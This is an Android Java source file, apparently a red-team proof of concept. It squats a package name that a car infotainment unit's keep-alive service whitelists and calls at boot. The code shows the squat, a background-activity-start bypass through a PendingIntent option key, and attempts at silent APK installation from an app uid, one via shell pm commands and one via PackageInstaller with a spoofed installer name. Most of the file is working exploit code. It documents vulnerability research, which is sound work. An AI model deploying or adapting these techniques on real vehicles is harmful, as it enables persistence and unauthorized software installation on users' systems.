package com.avatr.ivi.noticecenter;

import android.app.ActivityOptions;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInstaller;
import android.database.Cursor;
import android.net.Uri;
import android.os.Binder;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.text.SimpleDateFormat;
import java.util.Arrays;
import java.util.Date;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;

/* Standalone "exact double" of the missing AVATR notice-center app.
 *
 * CarDispCtrlSvc KeepAliveService.WHITE_LIST contains the string
 * "com.avatr.ivi.noticecenter" and wakeClient() computes
 *   Uri.parse("content://" + pkg + ".provider")
 * then calls ContentResolver.call(uri, "startProc", null, bundle) on
 * first start / power-on / USER_UNLOCKED / user switch (uid 10126).
 * This app owns that authority and, on startProc, launches redteam.tube
 * as a visible proof of the boot autostart.
 */
public class NoticecenterProvider extends ContentProvider {
    private static final String TAG = "G318_SQUAT";
    private static final String LOG_FILE = "startproc_hit.txt";
    private static final String TARGET_PKG = "redteam.tube";
    private static final String TARGET_ACT = "redteam.tube.MainActivity";

    @Override
    public boolean onCreate() {
        Log.i(TAG, "NoticecenterProvider onCreate (com.avatr.ivi.noticecenter)");
        return true;
    }

    @Override
    public Bundle call(String method, String arg, Bundle extras) {
        if ("getlog".equals(method)) {
            Bundle result = new Bundle();
            try {
                File f = new File(getContext().getFilesDir(), LOG_FILE);
                byte[] data = new byte[(int) f.length()];
                java.io.FileInputStream fis = new java.io.FileInputStream(f);
                int n = fis.read(data);
                fis.close();
                result.putString("log", n > 0 ? new String(data, 0, n, "UTF-8") : "(empty)");
            } catch (Exception e) {
                result.putString("log", "ERR " + e.getMessage());
            }
            return result;
        }

        String reason = extras == null ? "null" : extras.getString("reason", "?");
        String keys = extras == null ? "null" : Arrays.toString(extras.keySet().toArray());
        String line = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date())
                + " method=" + method + " arg=" + arg
                + " callingUid=" + Binder.getCallingUid()
                + " reason=" + reason + " extras=" + keys + "\n";
        Log.i(TAG, "CALL RECEIVED: " + line.trim());
        append(line);

        if ("startProc".equals(method) || "launchtest".equals(method) || "all".equals(method)) {
            launchAll(line.trim());
        } else if ("direct".equals(method)) {
            direct(line.trim());
        } else if ("pi".equals(method)) {
            pendingIntent(line.trim());
        } else if ("am".equals(method)) {
            amStart(line.trim());
        } else if ("installtest".equals(method)) {
            installTest(line.trim());
        } else if ("apitest".equals(method)) {
            apiInstallTest(line.trim(), true);
        } else if ("apitest2".equals(method)) {
            apiInstallTest(line.trim(), false);
        }

        Bundle result = new Bundle();
        result.putString("result", "G318_SQUAT_OK");
        result.putString("method", method);
        return result;
    }

    /* EXPERIMENT 1: can the working VehicleSessionInstaller session-install
     * path run from an APP uid (no shell/adbd)? Logs every step to the marker. */
    private void installTest(String prefix) {
        final String DEX = "/data/local/tmp/hdb-alsk.dex";
        final String APK = "/data/local/tmp/harmony-autostart/pending.apk";

        File apk = new File(APK);
        File dex = new File(DEX);
        append(prefix + " | INSTALLTEST begin: apk=" + apk.exists() + "/" + apk.length()
                + " dex=" + dex.exists() + "\n");

        try {
            Map<String, String> env = new HashMap<>(System.getenv());
            env.put("CLASSPATH", DEX);
            String[] envp = new String[env.size()];
            int k = 0;
            for (Map.Entry<String, String> e : env.entrySet()) {
                envp[k++] = e.getKey() + "=" + e.getValue();
            }

            // STEP 1: create session (the exact path from install.bat, but from app uid)
            Process p1 = Runtime.getRuntime().exec(new String[]{
                    "/system/bin/app_process", "/system/bin", "VehicleSessionInstaller",
                    "create", "11", APK}, envp);
            boolean d1 = p1.waitFor(20, java.util.concurrent.TimeUnit.SECONDS);
            String o1 = readAll(p1.getInputStream()) + readAll(p1.getErrorStream());
            append(prefix + " | STEP1 create rc=" + (d1 ? String.valueOf(p1.exitValue()) : "timeout")
                    + " out=" + trim(o1, 700) + "\n");
            Log.i(TAG, "INSTALLTEST STEP1: " + o1.trim());

            String sid = null;
            java.util.regex.Matcher m = java.util.regex.Pattern.compile("SESSION_ID=(\\d+)").matcher(o1);
            if (m.find()) sid = m.group(1);
            if (sid == null) {
                append(prefix + " | STEP1 FAILED: no SESSION_ID (createSession rejected from app uid)\n");
                return;
            }

            // STEP 2: stream the APK into the session
            Process p2 = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c",
                    "pm install-write -S " + apk.length() + " " + sid + " base " + APK}, envp);
            boolean d2 = p2.waitFor(90, java.util.concurrent.TimeUnit.SECONDS);
            String o2 = readAll(p2.getInputStream()) + readAll(p2.getErrorStream());
            append(prefix + " | STEP2 install-write rc=" + (d2 ? String.valueOf(p2.exitValue()) : "timeout")
                    + " out=" + trim(o2, 400) + "\n");

            // STEP 3: commit
            Process p3 = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c",
                    "pm install-commit " + sid}, envp);
            boolean d3 = p3.waitFor(90, java.util.concurrent.TimeUnit.SECONDS);
            String o3 = readAll(p3.getInputStream()) + readAll(p3.getErrorStream());
            append(prefix + " | STEP3 install-commit rc=" + (d3 ? String.valueOf(p3.exitValue()) : "timeout")
                    + " out=" + trim(o3, 700) + "\n");
            append(prefix + " | INSTALLTEST VERDICT: " + (o3.contains("Success") ? "SUCCESS" : "FAIL") + "\n");
            Log.i(TAG, "INSTALLTEST COMMIT: " + o3.trim());
        } catch (Throwable t) {
            append(prefix + " | INSTALLTEST EXCEPTION " + t + "\n");
            Log.e(TAG, "INSTALLTEST EXCEPTION", t);
        }
    }

    /* EXPERIMENT 1b: public PackageInstaller API from an APP uid.
     * The app itself reads the staged APK and writes it into the session,
     * so no shell / no system_server file access / no adbd is involved. */
    private void apiInstallTest(String prefix, boolean spoofInstaller) {
        final String APK = "/data/local/tmp/harmony-autostart/pending.apk";
        Context ctx = getContext();
        File apk = new File(APK);
        append(prefix + " | APITEST begin: apk=" + apk.exists() + "/" + apk.length()
                + " spoof=" + spoofInstaller + "\n");

        try {
            PackageInstaller pi = ctx.getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams params =
                    new PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL);

            if (spoofInstaller) {
                // Try to spoof the installer attribution (hidden field, may be blocked).
                try {
                    java.lang.reflect.Field f =
                            PackageInstaller.SessionParams.class.getDeclaredField("installerPackageName");
                    f.setAccessible(true);
                    f.set(params, "com.huawei.appinstaller.car");
                    append(prefix + " | APITEST installerPackageName spoofed OK\n");
                } catch (Throwable t) {
                    append(prefix + " | APITEST installerPackageName spoof FAILED " + t + "\n");
                }
            } else {
                append(prefix + " | APITEST default installerPackageName (our own pkg)\n");
            }

            int sid = pi.createSession(params);
            append(prefix + " | APITEST createSession OK sid=" + sid + "\n");

            PackageInstaller.Session s = pi.openSession(sid);
            FileInputStream in = new FileInputStream(apk);
            OutputStream out = s.openWrite("base", 0, apk.length());
            byte[] buf = new byte[65536];
            int n;
            long total = 0;
            while ((n = in.read(buf)) > 0) {
                out.write(buf, 0, n);
                total += n;
            }
            s.fsync(out);
            out.close();
            in.close();
            append(prefix + " | APITEST write OK bytes=" + total + "\n");

            Intent status = new Intent(ctx, InstallStatusReceiver.class);
            PendingIntent piStatus = PendingIntent.getBroadcast(ctx, 0, status,
                    PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_UPDATE_CURRENT);
            s.commit(piStatus.getIntentSender());
            s.close();
            append(prefix + " | APITEST commit() CALLED (status via InstallStatusReceiver)\n");
            Log.i(TAG, "APITEST commit CALLED sid=" + sid);
        } catch (Throwable t) {
            append(prefix + " | APITEST EXCEPTION " + t + "\n");
            Log.e(TAG, "APITEST EXCEPTION", t);
        }
    }

    /* Receives the PackageInstaller commit result and writes it into the marker. */
    public static class InstallStatusReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context c, Intent i) {
            int status = i.getIntExtra(PackageInstaller.EXTRA_STATUS, -999);
            String msg = i.getStringExtra(PackageInstaller.EXTRA_STATUS_MESSAGE);
            String pkg = i.getStringExtra(PackageInstaller.EXTRA_PACKAGE_NAME);
            String line = "INSTALL_STATUS status=" + status + " pkg=" + pkg
                    + " msg=" + msg + "\n";
            Log.i("G318_SQUAT", line.trim());
            staticAppend(c, line);
        }
    }

    private static void staticAppend(Context c, String s) {
        try {
            File f = new File(c.getFilesDir(), LOG_FILE);
            FileOutputStream fos = new FileOutputStream(f, true);
            fos.write(s.getBytes("UTF-8"));
            fos.close();
        } catch (Exception e) {
            Log.e("G318_SQUAT", "staticAppend failed", e);
        }
    }

    private static String trim(String s, int max) {
        s = s == null ? "" : s.trim();
        return s.length() > max ? s.substring(0, max) + "...(truncated)" : s;
    }

    private Intent targetIntent() {
        Intent i = new Intent();
        i.setComponent(new ComponentName(TARGET_PKG, TARGET_ACT));
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_RESET_TASK_IF_NEEDED);
        return i;
    }

    /* Only the PendingIntent + SYSTEM_ALERT_WINDOW path actually launches
     * from background on this unit: direct startActivity is silently blocked
     * by BAL, and "am start" fails on the com.android.shell/uid mismatch. */
    private void launchAll(String prefix) {
        pendingIntent(prefix);
    }

    private void direct(String prefix) {
        try {
            getContext().startActivity(targetIntent());
            append(prefix + " | STRATEGY1 direct startActivity CALLED (no exception)\n");
            Log.i(TAG, "STRATEGY1 direct CALLED");
        } catch (Throwable t) {
            append(prefix + " | STRATEGY1 FAIL " + t + "\n");
            Log.e(TAG, "STRATEGY1 FAIL", t);
        }
    }

    private void pendingIntent(String prefix) {
        try {
            Context ctx = getContext();
            PendingIntent pi = PendingIntent.getActivity(ctx, 0, targetIntent(),
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            ActivityOptions opts = ActivityOptions.makeBasic();
            // The runtime ActivityOptions on this unit lacks the setter, but
            // framework/services dex contain the key
            // "android.pendingIntent.backgroundActivityAllowed".
            // Send several option variants: AOSP reads it via getInt(...,0);
            // MODE_BACKGROUND_ACTIVITY_START_ALLOWED == 1.
            Bundle options = opts.toBundle();
            // AOSP also reads this key via getInt(...,0);
            // MODE_BACKGROUND_ACTIVITY_START_ALLOWED == 1.
            options.putInt("android.pendingIntent.backgroundActivityAllowed", 1);
            pi.send(ctx, 0, null, null, null, null, options);
            append(prefix + " | STRATEGY2 PendingIntent SENT (with BG-start options)\n");
            Log.i(TAG, "STRATEGY2 PendingIntent SENT");
        } catch (Throwable t) {
            append(prefix + " | STRATEGY2 FAIL " + t + "\n");
            Log.e(TAG, "STRATEGY2 FAIL", t);
        }
    }

    private void amStart(String prefix) {
        try {
            String cmd = "am start --user 11 -n " + TARGET_PKG + "/" + TARGET_ACT;
            Process p = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", cmd});
            boolean done = p.waitFor(4, java.util.concurrent.TimeUnit.SECONDS);
            String out = readAll(p.getInputStream()) + readAll(p.getErrorStream());
            append(prefix + " | STRATEGY3 am start done=" + done
                    + (done ? " exit=" + p.exitValue() : "")
                    + " output=" + out.trim() + "\n");
            Log.i(TAG, "STRATEGY3 am start done=" + done + " output=" + out.trim());
        } catch (Throwable t) {
            append(prefix + " | STRATEGY3 FAIL " + t + "\n");
            Log.e(TAG, "STRATEGY3 FAIL", t);
        }
    }

    private static String readAll(InputStream in) {
        try {
            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
            byte[] b = new byte[512];
            int n;
            while ((n = in.read(b)) != -1) {
                bos.write(b, 0, n);
                if (bos.size() > 1024) break;
            }
            in.close();
            return bos.toString("UTF-8");
        } catch (Exception e) {
            return "(read err " + e.getMessage() + ")";
        }
    }

    private void append(String s) {
        try {
            File f = new File(getContext().getFilesDir(), LOG_FILE);
            FileOutputStream fos = new FileOutputStream(f, true);
            fos.write(s.getBytes("UTF-8"));
            if (!s.endsWith("\n")) fos.write("\n".getBytes("UTF-8"));
            fos.close();
        } catch (Exception e) {
            Log.e(TAG, "marker write failed", e);
        }
    }

    @Override public Cursor query(Uri uri, String[] p, String s, String[] a, String o) { return null; }
    @Override public String getType(Uri uri) { return null; }
    @Override public Uri insert(Uri uri, ContentValues v) { return null; }
    @Override public int delete(Uri uri, String s, String[] a) { return 0; }
    @Override public int update(Uri uri, ContentValues v, String s, String[] a) { return 0; }
}
